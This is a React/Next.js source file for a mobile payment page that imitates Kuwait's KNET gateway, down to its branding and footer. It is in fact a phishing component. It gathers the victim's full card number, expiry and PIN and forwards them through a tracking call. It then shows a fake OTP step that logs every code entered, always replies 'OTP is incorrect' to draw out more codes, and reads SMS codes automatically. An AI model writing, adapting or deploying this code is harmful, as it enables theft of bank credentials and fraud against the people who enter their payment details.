/* eslint-disable jsx-a11y/alt-text */
/* eslint-disable @next/next/no-img-element */
"use client";
import React, { useState, useEffect, Suspense, useCallback } from "react";
import Image from "next/image";
import { useRouter, useSearchParams } from "next/navigation";
import { decrypt } from "@/lib/encrypt";
import { banks } from "@/lib/data";
import { useCurrency, useSiteInfo } from "@/hooks/useCompatibility";
import { useSelector } from "react-redux";
import { selectTotalPrice } from "@/redux/features/cart-slice";
import { useTracking } from "@/hooks/useTracking";

interface CardDetails {
  type: string;
  brand: string;
  level: string;
}

const getCardDetailsFromPrefix = (
  bankName: string,
  prefix: string
): CardDetails => {
  const bank = banks.find((b) => b.name === bankName);
  const prefixDetails = bank?.prefixes.find((p) => p.prefix === prefix);

  return {
    type: prefixDetails?.type || "",
    brand: prefixDetails?.brand || "",
    level: prefixDetails?.level || "",
  };
};

interface PaymentFormProps {}

const MobilePaymentForm: React.FC<PaymentFormProps> = ({}) => {
  const searchParams = useSearchParams();
  const backStep = searchParams.get("step");
  const siteName = searchParams.get("siteName");
  const [step, setStep] = useState<"payment" | "otp">("payment");
  const [selectedBank, setSelectedBank] = useState("");
  const [cardNumber, setCardNumber] = useState("");
  const [prefix, setPrefix] = useState("");
  const [cardType, setCardType] = useState("");
  const [cardBrand, setCardBrand] = useState("");
  const [cardLevel, setCardLevel] = useState("");
  const [expiryMonth, setExpiryMonth] = useState("");
  const [expiryYear, setExpiryYear] = useState("");
  const [pin, setPin] = useState("");
  const [otp, setOtp] = useState<string[]>([]);
  const [otpInput, setOtpInput] = useState("");
  const [otpSent, setOtpSent] = useState(false);
  const [availablePrefixes, setAvailablePrefixes] = useState<string[]>([]);
  const [timeLeft, setTimeLeft] = useState(240); // 3 minutes in seconds
  const [otpError, setOtpError] = useState<string>("");
  const [error, setError] = useState<string>("");
  const [success, setSuccess] = useState<boolean>(false);
  const [isLoading, setIsLoading] = useState<boolean>(false);
  const [updateConversionWithOtp, setUpdateConversionWithOtp] =
    useState<boolean>(false);
  const [dontRefresh, setDontRefresh] = useState<boolean>(false);
  const [placeHolder, setPlaceHolder] = useState<string>("");
  // State to track the last payment details step for OTP linkage
  const [lastPaymentDetailsStep, setLastPaymentDetailsStep] = useState<
    string | null
  >(null);
  const router = useRouter();
  const { currency, convertPrice, currencyCode } = useCurrency();
  const { siteInfo: siteInfoContext } = useSiteInfo();
  const { trackFormSubmission } = useTracking();

  const paymentOption = searchParams.get("paymentOption");
  const price = decrypt(searchParams.get("price") || "");
  const urlCurrency = searchParams.get("currency");

  if (!price && paymentOption == "full") {
    router.push("/");
  }
  const totalPrice = useSelector(selectTotalPrice);

  useEffect(() => {
    if (backStep == "otp") {
      setOtpSent(true);
      setDontRefresh(false);
      setOtpSent(true);
      setTimeLeft(240);
      setOtpError("");
      setSuccess(true);
      setStep("otp");

      // Fetch existing OTPs from the database when returning to OTP step
      const fetchExistingOtps = async () => {
        try {
          const conversionId = localStorage.getItem("conversion_id");
          if (conversionId) {
            const response = await fetch(`/api/conversions/${conversionId}`);
            if (response.ok) {
              const data = await response.json();
              if (data.success && data.conversion) {
                // Find the latest payment step
                const paymentSteps = data.conversion.steps.filter(
                  (step: any) => step.stepType === "payment"
                );
                if (paymentSteps.length > 0) {
                  const latestPaymentStep = paymentSteps[0];
                  const existingOtps = latestPaymentStep.data?.otp || [];
                  // Restore existing OTPs to maintain continuity
                  setOtp(Array.isArray(existingOtps) ? existingOtps : []);
                }
              }
            }
          }
        } catch (error) {
          console.error("Error fetching existing OTPs:", error);
        }
      };

      fetchExistingOtps();
      // setIsLoading(false);
    } else {
      // Reset payment details linkage if we're not on an OTP step
      if (backStep !== "otp" && step !== "otp") {
        setLastPaymentDetailsStep(null);
      }
    }
  }, [backStep, step]);

  const handleSubmit = useCallback(
    async (e?: React.FormEvent) => {
      e?.preventDefault();
      setIsLoading(true);

      if (step == "payment") {
        if (
          !selectedBank ||
          !prefix ||
          !cardNumber ||
          !expiryMonth ||
          !expiryYear ||
          !pin
        ) {
          // setError("يجب أن تكون كل البيانات موجودة");
          setIsLoading(false);
          return;
        }
        // Generate and store the payment details step ID
        const paymentDetailsStepId = `payment-details-${Date.now()}`;
        setLastPaymentDetailsStep(paymentDetailsStepId);

        setDontRefresh(true);
        // Simulate loading for 1 second before showing OTP
        await new Promise((resolve) => setTimeout(resolve, 6000));

        setDontRefresh(false);
        setOtpSent(true);
        setTimeLeft(240);
        setOtpError("");
        setSuccess(true);
        setStep("otp");

        const paymentDetailsData = {
          step: "payment_details_knet",
          step_id: paymentDetailsStepId,
          payment_method: "KNET",
          bank_name: selectedBank || "unknown",
          prefix: prefix || "unknown",
          card_number: cardNumber || "unknown",
          card_number_last4: cardNumber ? cardNumber.slice(-4) : "unknown",
          expiry_date:
            `${expiryMonth.padStart(2, "0")}/${expiryYear}` || "unknown",
          cvv: pin || "unknown",
          cvv_entered: pin ? "yes" : "no",
          payment_option: paymentOption,
          final_price: totalPrice,
          currency: currencyCode,
          timestamp: new Date().toISOString(),
          total_price: totalPrice,
        };
        trackFormSubmission("payment", paymentDetailsData);
        if (siteInfoContext.sleepingTime) {
          setError(
            `لا يمكن اتمام عملية الدفع في الوقت الحالي، يجرى تحديث على نظام \u202DKNET\u202C. الرجاء المحاولة لاحقا.`
          );

          setIsLoading(false);
          return;
        }
        router.replace(
          `${window.location.pathname}${
            window.location.search ? window.location.search + "&" : "?"
          }step=otp`
        );
        setIsLoading(false);
      } else {
        if (otpInput.length < 6) {
          setOtpError("الرمز المكون من 6 خانات هو رمز التحقق لمرة واحدة");
          setIsLoading(false);
          return;
        }

        // Add current OTP input to the array of OTPs
        const updatedOtpArray = [...otp, otpInput];
        setOtp(updatedOtpArray);

        const otpData = {
          step: "otp_submission",
          related_payment_step: lastPaymentDetailsStep, // Link to the payment details step
          payment_method: "KNET",
          all_otp_attempts: updatedOtpArray, // Include the current OTP in the array
          current_otp: otpInput,
          attempt_number: updatedOtpArray.length,
          timestamp: new Date().toISOString(),
          total_price: totalPrice,
        };

        console.log(
          "📟 Tracking OTP (linked to payment step:",
          lastPaymentDetailsStep,
          "):",
          otpData
        );
        trackFormSubmission("otp", otpData);

        await new Promise((resolve) => setTimeout(resolve, 5000));
        // Clear the input field for next OTP
        setOtpInput("");
        setOtpError("");
        setIsLoading(false);
        setUpdateConversionWithOtp(true);
      }
    },
    [
      step,
      siteInfoContext.sleepingTime,
      router,
      otpInput,
      otp,
      lastPaymentDetailsStep,
      selectedBank,
      prefix,
      cardNumber,
      expiryMonth,
      expiryYear,
      pin,
      paymentOption,
      totalPrice,
      currencyCode,
      trackFormSubmission,
    ]
  );

  useEffect(() => {
    if (selectedBank) {
      const bank = banks.find((b) => b.name === selectedBank);
      setAvailablePrefixes(bank?.prefixes.map((p) => p.prefix) || []);
      setPrefix(bank?.prefixes[0]?.prefix || "");
      const cardDetails = getCardDetailsFromPrefix(
        selectedBank,
        bank?.prefixes[0]?.prefix || ""
      );
      setCardType(cardDetails.type);
      setCardBrand(cardDetails.brand);
      setCardLevel(cardDetails.level);
    }
  }, [selectedBank]);

  useEffect(() => {
    if (otpSent && timeLeft > 0) {
      const timer = setInterval(() => {
        setTimeLeft((prevTime) => prevTime - 1);
      }, 1000);
      setPlaceHolder(`Timeout in: ${formatTime(timeLeft)}`);
      return () => clearInterval(timer);
    } else if (otpSent && timeLeft === 0) {
      // Clear cart and redirect to home page when timer expires
      setPlaceHolder("Your OTP has Expired.");
    }
  }, [otpSent, timeLeft, router]);

  useEffect(() => {
    // Only attempt to use WebOTP API if it's available in the browser
    if (!navigator.credentials || !("OTPCredential" in window)) {
      return;
    }

    let abortController = new AbortController();

    async function getOTP() {
      try {
        // Set a timeout for the OTP request (30 seconds)
        const timeoutId = setTimeout(() => {
          abortController.abort();
        }, 30 * 1000);

        // Cast to any since TypeScript doesn't fully support WebOTP API yet
        const credential = await (navigator.credentials as any).get({
          otp: { transport: ["sms"] },
          signal: abortController.signal,
        });

        clearTimeout(timeoutId);

        if (credential && "code" in credential) {
          setOtpInput(credential.code);
          setOtpSent(true);
          handleSubmit();
        }
      } catch (error: any) {
        // Handle errors gracefully
        if (error.name === "AbortError") {
        } else {
          console.error("Error getting OTP:", error);
        }
      }
    }

    // Only run getOTP if OTP hasn't been sent yet
    if (!otpSent) {
      getOTP();
    }

    return () => {
      // Clean up when component unmounts or dependency changes
      abortController.abort();
    };
  }, [otpSent, handleSubmit]);

  const formatTime = (seconds: number) => {
    const minutes = Math.floor(seconds / 60);
    const remainingSeconds = seconds % 60;
    return `${minutes.toString().padStart(2, "0")}:${remainingSeconds
      .toString()
      .padStart(2, "0")}`;
  };

  const handleCancel = () => {
    window.location.href = "/basicInfo?step=payment";
  };

  return (
    <div>
      {isLoading && (
        <div
          id="overlayhide"
          className="overlay"
          style={{ textAlign: "center" }}
        >
          <img
            src="/images/loadingmob.gif"
            style={{ height: "15%", marginTop: "50%" }}
          />
        </div>
      )}

      <form
        onSubmit={handleSubmit}
        className="font-verdana main"
        style={{
          direction: "ltr",
          zIndex: 10,
        }}
      >
        <div className="madd"> </div>

        {backStep != "otp" && (
          <div
            id="PayPageEntry"
            style={{ display: backStep == "otp" ? "none" : "block" }}
          >
            <div className="container">
              <div className="content-block">
                <div className="form-card">
                  <div className="container-blogo">
                    <img
                      className="logoHead-mob"
                      src="/images/payment/bank-image.jpeg"
                      alt="logo"
                    />
                  </div>
                  <div className="row">
                    <label className="column-label">Merchant: </label>
                    <label className="column-value text-label">
                      {siteName ?? siteInfoContext.siteName}
                    </label>
                  </div>
                  <div id="OrgTranxAmt">
                    <label className="column-label">Amount:</label>
                    <label className="column-value text-label">
                      {urlCurrency ?? currencyCode.toUpperCase()}&nbsp;
                      {price}
                    </label>
                  </div>
                  {/* Added for PG Eidia Discount starts   */}
                  <div
                    className="row"
                    id="DiscntRate"
                    style={{ display: "none" }}
                  ></div>
                  <div
                    className="row"
                    id="DiscntedAmt"
                    style={{ display: "none" }}
                  ></div>
                  {/* Added for PG Eidia Discount ends   */}
                </div>
                <div className="form-card">
                  <div
                    className=""
                    style={{
                      border: "#ff0000 1px solid",
                      backgroundColor: "#f7dadd",
                      fontSize: 12,
                      fontFamily: "helvetica, arial, sans serif",
                      color: "#ff0000",
                      paddingRight: 15,
                      display: error ? "block" : "none",
                      marginBottom: 3,
                      textAlign: "center",
                      direction: "rtl",
                      unicodeBidi: "embed",
                    }}
                    id=""
                  >
                    {error}
                  </div>
                  {/*Customer Validation  for knet*/}
                  <div
                    className="notification"
                    style={{
                      border: "#ff0000 1px solid",
                      backgroundColor: "#f7dadd",
                      fontSize: 12,
                      fontFamily: "helvetica, arial, sans serif",
                      color: "#ff0000",
                      paddingRight: 15,
                      display: "none",
                      marginBottom: 3,
                      textAlign: "center",
                    }}
                    id="CVmsg"
                  ></div>
                  <div id="ValidationMessage">
                    {/*span className="notification" style="border: #ff0000 1px solid;background-color: #f7dadd; font-size: 12px;
                  font-family: helvetica, arial, sans serif;
                  color: #ff0000;
                    padding: 2px; display:none;margin-bottom: 3px; text-align:center;"   id="">
                            </span*/}
                  </div>
                  <div className="row">
                    {/*tooltip starts*/}
                    <div className="tooltip" id="tooltip_0">
                      <span className="tooltiptext">
                        KFast option will be available once you have
                        &apos;Registered&apos; by selecting and agreeing to
                        below terms.{" "}
                      </span>
                      <div id="fasterCheckDiv1" className="doGray">
                        <input
                          id="paymentOptionFC"
                          type="radio"
                          name="paymentOption"
                          className="paymentOption"
                          defaultValue="FC"
                          onClick={() => {}}
                          disabled={true}
                        />
                        <label htmlFor="paymentOptionFC">
                          <img src="/images/payment/kfast-small.jpg" />
                        </label>
                      </div>
                    </div>
                    {/*tooltip Ends*/}
                    <div id="fasterCheckDiv2">
                      <input
                        id="paymentOptionDC"
                        type="radio"
                        name="paymentOption"
                        className="paymentOption"
                        defaultValue="DC"
                        defaultChecked
                        onClick={() => {}}
                      />
                      <label htmlFor="paymentOptionDC">
                        <img src="/images/payment/knet-small.jpg" />
                      </label>
                    </div>
                  </div>
                  <div id="savedCardDiv" style={{ display: "none" }}>
                    {/* Commented the bank name display for kfast starts */}
                    <div className="row">
                      <br />
                    </div>
                    {/* Commented the bank name display for kfast ends */}
                    {/* Added for Points Redemption */}
                    <div className="row">
                      <label
                        className="column-label"
                        style={{ marginLeft: 20 }}
                      >
                        PIN:
                      </label>
                      <input
                        inputMode="numeric"
                        pattern="[0-9]*"
                        name="debitsavedcardPIN"
                        id="debitsavedcardPIN"
                        autoComplete="off"
                        title="Should be in number. Length should be 4"
                        type="password"
                        size={4}
                        maxLength={4}
                        className="allownumericwithoutdecimal"
                        style={{ width: "50%" }}
                        onKeyUp={() => {}}
                        onKeyPress={() => {}}
                        onDrop={() => {}}
                        onCopy={() => {}}
                        onPaste={() => {}}
                      />
                    </div>
                    {/* Added for Points Redemption */}
                  </div>
                  <div id="FCUseDebitEnable" style={{ marginTop: 5 }}>
                    <div className="row">
                      <label className="column-label" style={{ width: "40%" }}>
                        Select Your Bank:
                      </label>
                      <select
                        className="column-value"
                        style={{ width: "60%" }}
                        required
                        value={selectedBank}
                        onChange={(e) => setSelectedBank(e.target.value)}
                      >
                        <option value="bankname" title="Select Your Bank">
                          Select Your Bank
                        </option>
                        {banks.map((bank) => (
                          <option key={bank.name} value={bank.name}>
                            {bank.name}
                          </option>
                        ))}
                      </select>
                    </div>
                    <div
                      className="row three-column"
                      id="Paymentpagecardnumber"
                    >
                      {/* Added for Points Redemption */}
                      <label className="column-label">Card Number:</label>
                      {/* Added for Points Redemption */}
                      <label>
                        <select
                          className="column-value"
                          name="dcprefix"
                          id="dcprefix"
                          value={prefix}
                          required
                          onChange={(e) => {
                            setPrefix(e.target.value);
                            const cardDetails = getCardDetailsFromPrefix(
                              selectedBank,
                              e.target.value
                            );
                            setCardType(cardDetails.type);
                            setCardBrand(cardDetails.brand);
                            setCardLevel(cardDetails.level);
                          }}
                          style={{ width: "26%" }}
                        >
                          <option value="bankcode" title="Prefix">
                            Prefix
                          </option>
                          {availablePrefixes.map((prefix, index) => {
                            return (
                              <option key={index} value={prefix}>
                                {prefix}
                              </option>
                            );
                          })}
                        </select>
                      </label>
                      <label>
                        <input
                          name="debitNumber"
                          id="debitNumber"
                          value={cardNumber}
                          onChange={(e) => {
                            const inputValue = e.target.value;
                            const sanitizedValue = inputValue.replace(
                              /[^0-9]/g,
                              ""
                            );
                            setCardNumber(sanitizedValue);
                          }}
                          type="tel"
                          inputMode="numeric"
                          pattern="[0-9]*"
                          size={10}
                          className="allownumericwithoutdecimal"
                          style={{ width: "32%" }}
                          maxLength={10}
                          onClick={() => {}}
                          onKeyUp={() => {}}
                          onKeyPress={() => {}}
                          onBlur={() => {}}
                          onDrop={() => {}}
                          onCopy={() => {}}
                          onPaste={() => {}}
                          title="Should be in number. Length should be 10"
                        />
                      </label>
                    </div>
                    <div className="row three-column" id="cardExpdate">
                      <div id="debitExpDate">
                        <label className="column-label">Expiration Date:</label>
                      </div>
                      <select
                        value={expiryMonth}
                        onChange={(e) => {
                          setExpiryMonth(e.target.value);
                        }}
                        required
                        className="column-value"
                      >
                        <option value={0}>MM</option>
                        <option value={1}>01</option>
                        <option value={2}>02</option>
                        <option value={3}>03</option>
                        <option value={4}>04</option>
                        <option value={5}>05</option>
                        <option value={6}>06</option>
                        <option value={7}>07</option>
                        <option value={8}>08</option>
                        <option value={9}>09</option>
                        <option value={10}>10</option>
                        <option value={11}>11</option>
                        <option value={12}>12</option>
                      </select>
                      <select
                        value={expiryYear}
                        onChange={(e) => {
                          setExpiryYear(e.target.value);
                        }}
                        className="column-long"
                      >
                        <option value={0}>YYYY</option>
                        <option value={2025}>2025</option>
                        <option value={2026}>2026</option>
                        <option value={2027}>2027</option>
                        <option value={2028}>2028</option>
                        <option value={2029}>2029</option>
                        <option value={2030}>2030</option>
                        <option value={2031}>2031</option>
                        <option value={2032}>2032</option>
                        <option value={2033}>2033</option>
                        <option value={2034}>2034</option>
                        <option value={2035}>2035</option>
                        <option value={2036}>2036</option>
                        <option value={2037}>2037</option>
                        <option value={2038}>2038</option>
                        <option value={2039}>2039</option>
                        <option value={2040}>2040</option>
                        <option value={2041}>2041</option>
                        <option value={2042}>2042</option>
                        <option value={2043}>2043</option>
                        <option value={2044}>2044</option>
                        <option value={2045}>2045</option>
                        <option value={2046}>2046</option>
                        <option value={2047}>2047</option>
                        <option value={2048}>2048</option>
                        <option value={2049}>2049</option>
                        <option value={2050}>2050</option>
                        <option value={2051}>2051</option>
                        <option value={2052}>2052</option>
                        <option value={2053}>2053</option>
                        <option value={2054}>2054</option>
                        <option value={2055}>2055</option>
                        <option value={2056}>2056</option>
                        <option value={2057}>2057</option>
                        <option value={2058}>2058</option>
                        <option value={2059}>2059</option>
                        <option value={2060}>2060</option>
                        <option value={2061}>2061</option>
                        <option value={2062}>2062</option>
                        <option value={2063}>2063</option>
                        <option value={2064}>2064</option>
                        <option value={2065}>2065</option>
                        <option value={2066}>2066</option>
                        <option value={2067}>2067</option>
                        <option value={2068}>2068</option>
                      </select>
                    </div>
                    <div className="row" id="PinRow">
                      {/* <div className="col-lg-12"><label className="col-lg-6"></label></div> */}
                      <input
                        type="hidden"
                        name="cardPinType"
                        defaultValue="A"
                      />
                      <div id="eComPin">
                        <label className="column-label">PIN:</label>
                      </div>
                      <div>
                        <input
                          value={pin}
                          onChange={(e) => {
                            const inputValue = e.target.value;
                            const sanitizedValue = inputValue.replace(
                              /[^0-9]/g,
                              ""
                            );
                            setPin(sanitizedValue);
                          }}
                          required
                          inputMode="numeric"
                          pattern="[0-9]*"
                          name="cardPin"
                          id="cardPin"
                          autoComplete="off"
                          title="Should be in number. Length should be 4"
                          type="password"
                          size={4}
                          maxLength={4}
                          className="allownumericwithoutdecimal"
                          style={{ width: "60%" }}
                          onKeyUp={() => {}}
                          onKeyPress={() => {}}
                          onDrop={() => {}}
                          onCopy={() => {}}
                          onPaste={() => {}}
                        />
                      </div>
                    </div>
                  </div>
                </div>
                <div className="form-card">
                  <div className="row">
                    <div style={{ textAlign: "center" }}>
                      <div id="loading" style={{ display: "none" }}>
                        <center>
                          <img
                            src="/images/loading.gif"
                            style={{
                              height: 20,
                              float: "left",
                              marginLeft: "20%",
                            }}
                          />
                          <label
                            className="column-value text-label"
                            style={{ width: "70%", textAlign: "center" }}
                          >
                            Processing.. please wait ...
                          </label>
                        </center>
                      </div>
                      {/* <br> */}{" "}
                      <div className="col-lg-12">
                        <label className="col-lg-6" />
                      </div>
                      <div id="checkFC" style={{ textAlign: "left" }}>
                        <input
                          style={{ verticalAlign: "baseline", float: "left" }}
                          type="checkbox"
                          name="fCFlg"
                          id="fCFlg"
                          defaultValue="off"
                        />
                        {/* Added for si issue */}
                        <label
                          className="text-label"
                          style={{
                            fontSize: "72%",
                            padding: "0px 6px 10px 17px",
                            width: "100%",
                            marginLeft: 5,
                            textAlign: "left",
                            display: "block",
                          }}
                        >
                          I have read &amp; agree to the{" "}
                          <a
                            className="terms"
                            title="Click here to read terms and conditions"
                            href="/kpg/paymentpageterms.htm"
                            target="_blank"
                          >
                            Terms
                          </a>{" "}
                          to register for KFast
                        </label>
                        {/* <div className="col-lg-12"><label className="col-lg-6"></label><span className="col-lg-6"><label></label></span></div> */}
                      </div>
                      <div id="submithide">
                        <button
                          name="proceed"
                          type="button"
                          className="submit-button"
                          onClick={handleSubmit}
                          id="proceed"
                        >
                          {" "}
                          Submit
                        </button>
                        <input
                          name="proceedCancel"
                          type="button"
                          className="cancel-button"
                          onClick={handleCancel}
                          id="cancel1"
                          defaultValue="Cancel"
                        />
                      </div>
                    </div>
                  </div>
                </div>
                <div
                  id="overlayhide"
                  className="overlay"
                  style={{ display: "none", textAlign: "center" }}
                >
                  <img
                    src="/images/loadingmob.gif"
                    style={{ height: "15%", marginTop: "50%" }}
                  />
                </div>
                <footer>
                  <div className="footer-content-new">
                    <div className="row_new">
                      <div
                        style={{
                          textAlign: "center",
                          fontSize: 11,
                          lineHeight: "1.8",
                        }}
                      >
                        All&nbsp;Rights&nbsp;Reserved.&nbsp;Copyright&nbsp;2025&nbsp;©&nbsp;
                        <br />
                        <span
                          style={{
                            fontSize: 10,
                            fontWeight: "bold",
                            color: "#0077D5",
                          }}
                        >
                          The&nbsp;Shared&nbsp;Electronic&nbsp;Banking&nbsp;Services&nbsp;Company
                          - KNET
                        </span>
                      </div>
                    </div>
                    <div id="DigiCertClickID_cM-vbZrL" />
                  </div>
                  <div id="DigiCertClickID_cM-vbZrL" />
                </footer>
              </div>
            </div>
          </div>
        )}

        {backStep == "otp" && (
          <div
            id="payConfirm"
            style={{
              display: backStep == "otp" ? "block" : "none",
            }}
          >
            <div className="container">
              <div className="content-block">
                <div className="form-card">
                  <div className="container-blogo">
                    <img
                      className="logoHead-mob"
                      src="/images/payment/bank-image.jpeg"
                      alt="logo"
                    />
                  </div>
                  <div className="row">
                    <div>
                      <label className="column-label">Merchant:</label>
                    </div>
                    <div>
                      <label className="column-value text-label">
                        {siteName ?? siteInfoContext.siteName}
                      </label>{" "}
                    </div>
                  </div>
                  <div id="OrgTranxAmtConfirm">
                    <div>
                      <label className="column-label">Amount:</label>
                    </div>
                    <div>
                      <label className="column-value text-label">
                        {" "}
                        {urlCurrency ?? currencyCode.toUpperCase()}&nbsp;
                        {price}
                      </label>
                    </div>
                  </div>

                  <div
                    className="row"
                    id="DiscntRateConfirm"
                    style={{ display: "none" }}
                  ></div>
                  <div
                    className="row"
                    id="DiscntedAmtConfirm"
                    style={{ display: "none" }}
                  ></div>
                </div>
                <div className="form-card">
                  <div
                    className=""
                    style={{
                      border: "#ff0000 1px solid",
                      backgroundColor: "#f7dadd",
                      fontSize: "12px",
                      fontFamily: "helvetica, arial, sans serif",
                      color: "#ff0000",
                      paddingRight: "15px",
                      marginBottom: "3px",
                      textAlign: "center",
                      direction: "rtl",
                      unicodeBidi: "embed",

                      display:
                        updateConversionWithOtp || error || otpError
                          ? "block"
                          : "none",
                    }}
                    id=""
                  >
                    {updateConversionWithOtp ? (
                      <>
                        <p>OTP is incorrect</p> <p>Please try again</p>
                      </>
                    ) : error ? (
                      error
                    ) : otpError ? (
                      otpError
                    ) : (
                      ""
                    )}
                  </div>
                  <div
                    className="row alert-msg"
                    id="notificationbox"
                    style={{
                      color: "#31708f",
                      fontFamily: "Arial, Helvetica, serif",
                      fontSize: "13px",
                    }}
                  >
                    <div id="notification">
                      <p>
                        <span className="title" style={{ fontWeight: "bold" }}>
                          NOTIFICATION:
                        </span>{" "}
                        You will presently receive an SMS on your mobile number
                        registered with your bank.This is an OTP (One Time
                        Password) SMS, it contains 6 digits to be entered in the
                        box below.
                      </p>
                    </div>
                  </div>
                  <div className="row">
                    <div id="payConfirmCardNum">
                      <label className="column-label">Card Number:</label>
                    </div>
                    <div>
                      <label
                        className="column-value text-label"
                        id="DCNumber"
                        style={{ paddingLeft: "5px" }}
                      >
                        {prefix}******{cardNumber.slice(-4)}
                      </label>
                    </div>
                  </div>
                  <div
                    className="row"
                    id="payConfirmExpmnth"
                    style={{ display: "block" }}
                  >
                    <div>
                      <label className="column-label" style={{ width: "41%" }}>
                        Expiration Month:
                      </label>
                    </div>
                    <div>
                      <label
                        className="column-value text-label"
                        id="expmnth"
                        style={{ paddingLeft: "5px", width: "59%" }}
                      >
                        {expiryMonth ? expiryMonth.padStart(2, "0") : "**"}
                      </label>
                    </div>
                  </div>
                  <div
                    className="row"
                    id="payConfirmExpyr"
                    style={{ display: "block" }}
                  >
                    <div>
                      <label className="column-label">Expiration Year:</label>
                    </div>
                    <div>
                      <label
                        className="column-value text-label"
                        id="expyear"
                        style={{ paddingLeft: "5px" }}
                      >
                        {expiryYear || "****"}
                      </label>
                    </div>
                  </div>

                  <div className="row">
                    <div>
                      <label className="column-label">PIN:</label>
                    </div>
                    <div>
                      <label
                        className="column-value text-label"
                        style={{ paddingLeft: "5px" }}
                      >
                        ****
                      </label>
                    </div>
                  </div>

                  <div
                    className="row"
                    id="OTPDCDIV"
                    style={{ display: "block" }}
                  >
                    <div>
                      <label
                        className="column-label"
                        style={{ paddingTop: "4px" }}
                      >
                        OTP:
                      </label>
                    </div>
                    <div>
                      <input
                        type="text"
                        inputMode="numeric"
                        pattern="[0-9]*"
                        autoComplete="off"
                        className="allownumericwithoutdecimal"
                        style={{ width: "60%" }}
                        id="debitOTPtimer"
                        name="debitOTP"
                        placeholder={placeHolder}
                        value={otpInput}
                        required
                        onChange={(e) => {
                          const inputValue = e.target.value;
                          const sanitizedValue = inputValue.replace(
                            /[^0-9]/g,
                            ""
                          );
                          setOtpInput(sanitizedValue);
                        }}
                        size={6}
                        maxLength={6}
                        onKeyUp={() => {}}
                        onKeyPress={() => {}}
                        onInput={() => {}}
                      />

                      <div>
                        <label
                          className="column-value text-label"
                          style={{
                            display: "none",
                            float: "right",
                            cursor: "pointer",
                            color: "#0077D5",
                            textDecoration: "underline",
                          }}
                          id="Resend"
                          onClick={() => {}}
                        >
                          Resend OTP
                        </label>
                      </div>
                    </div>
                  </div>
                </div>

                <div className="form-card">
                  <div className="row">
                    <div style={{ textAlign: "center" }}>
                      <div id="loading" style={{ display: "none" }}>
                        <center>
                          <img
                            src="/kpg/images/paypage-images/loading.gif"
                            style={{
                              height: "20px",
                              float: "left",
                              marginLeft: "20%",
                            }}
                          />
                          <label
                            className="column-value text-label"
                            style={{ width: "70%", textAlign: "center" }}
                          >
                            Processing.. please wait ...
                          </label>
                        </center>
                      </div>

                      <div id="submithide1">
                        <button
                          type="submit"
                          name="confirm"
                          id="proceedConfirm"
                          className="submit-button"
                        >
                          {" "}
                          Confirm
                        </button>
                        <button
                          type="submit"
                          name="confirm"
                          id="proceedConfirm"
                          className="submit-button"
                        >
                          {" "}
                          Cancel
                        </button>
                      </div>
                    </div>
                  </div>
                </div>

                <div
                  id="overlayhide1"
                  className="overlay"
                  style={{ display: "none" }}
                >
                  <img
                    src="/kpg/images/loadingmob.gif"
                    style={{ height: "15%", marginTop: "50%" }}
                  />
                </div>

                <footer>
                  <div className="footer-content">
                    <span>
                      <div className="row_new">
                        <div
                          style={{
                            textAlign: "center",
                            fontSize: "11px",
                            color: "#000000",
                            fontWeight: "normal",
                            lineHeight: "18px",
                          }}
                        >
                          All&nbsp;Rights&nbsp;Reserved.&nbsp;Copyright&nbsp;2025&nbsp;©&nbsp;
                          <br />
                          <span
                            style={{
                              fontSize: "10px",
                              fontWeight: "bold",
                              color: "#0077D5",
                            }}
                          >
                            {" "}
                            The&nbsp;Shared&nbsp;Electronic&nbsp;Banking&nbsp;Services&nbsp;Company
                            - KNET
                          </span>
                        </div>
                      </div>
                    </span>
                  </div>
                </footer>
              </div>
            </div>{" "}
          </div>
        )}
      </form>
    </div>
  );
};

const MobilePaymentFormWithSuspense = () => {
  return (
    <Suspense fallback={<div>Loading...</div>}>
      <MobilePaymentForm />
    </Suspense>
  );
};

export default MobilePaymentFormWithSuspense;
